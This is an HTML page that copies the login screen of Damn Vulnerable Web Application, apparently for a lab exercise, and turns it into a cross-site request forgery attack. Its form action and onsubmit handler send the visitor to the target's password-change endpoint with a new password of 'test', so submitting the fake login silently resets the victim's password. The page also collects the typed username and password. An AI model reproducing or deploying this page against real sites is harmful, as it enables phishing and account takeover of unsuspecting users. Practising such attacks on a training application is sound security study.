
<!DOCTYPE html PUBLIC "-//W3C//DTD XHTML 1.0 Strict//EN" "http://www.w3.org/TR/xhtml1/DTD/xhtml1-strict.dtd">

<html xmlns="http://www.w3.org/1999/xhtml">

	<head>

		<meta http-equiv="Content-Type" content="text/html; charset=UTF-8" />

		<title>Login :: Damn Vulnerable Web Application (DVWA) v1.10 *Development*</title>

		<link rel="stylesheet" type="text/css" href="./login.css" />

	</head>

	<body>

	<div id="wrapper">

	<div id="header">

	<br />

	<p><img src="http://172.16.195.254:8001/dvwa/images/login_logo.png" /></p>

	<br />

	</div> <!--<div id="header">-->

	<div id="content">

	<form action="http://172.16.195.254:8001/vulnerabilities/csrf/?password_new=test&password_conf=test&Change=Change#" method="get">

	<fieldset>

			<label for="user">Username</label> <input type="text" class="loginInput" size="20" name="username"><br />


			<label for="pass">Password</label> <input type="password" class="loginInput" AUTOCOMPLETE="off" size="20" name="password"><br />

			<br />

			<p class="submit"><input type="submit" value="Login" name="Login" onsubmit="window.location.href = 'http://172.16.192.254:8001/vulnerabilities/csrf/?password_new=test&password_conf=test&Change=Change#'"></p>

	</fieldset>

	<input type='hidden' name='user_token' value='48ee47008694a763e881b9ae29120437' />

	</form>

	<br />

	

	<br />
	<br />
	<br />
	<br />
	<br />
	<br />
	<br />
	<br />

	<!-- <img src="dvwa/images/RandomStorm.png" /> -->
	</div > <!--<div id="content">-->

	<div id="footer">

	<p><a href="http://www.dvwa.co.uk/" target="_blank">Damn Vulnerable Web Application (DVWA)</a></p>

	</div> <!--<div id="footer"> -->

	</div> <!--<div id="wrapper"> -->

	</body>

</html>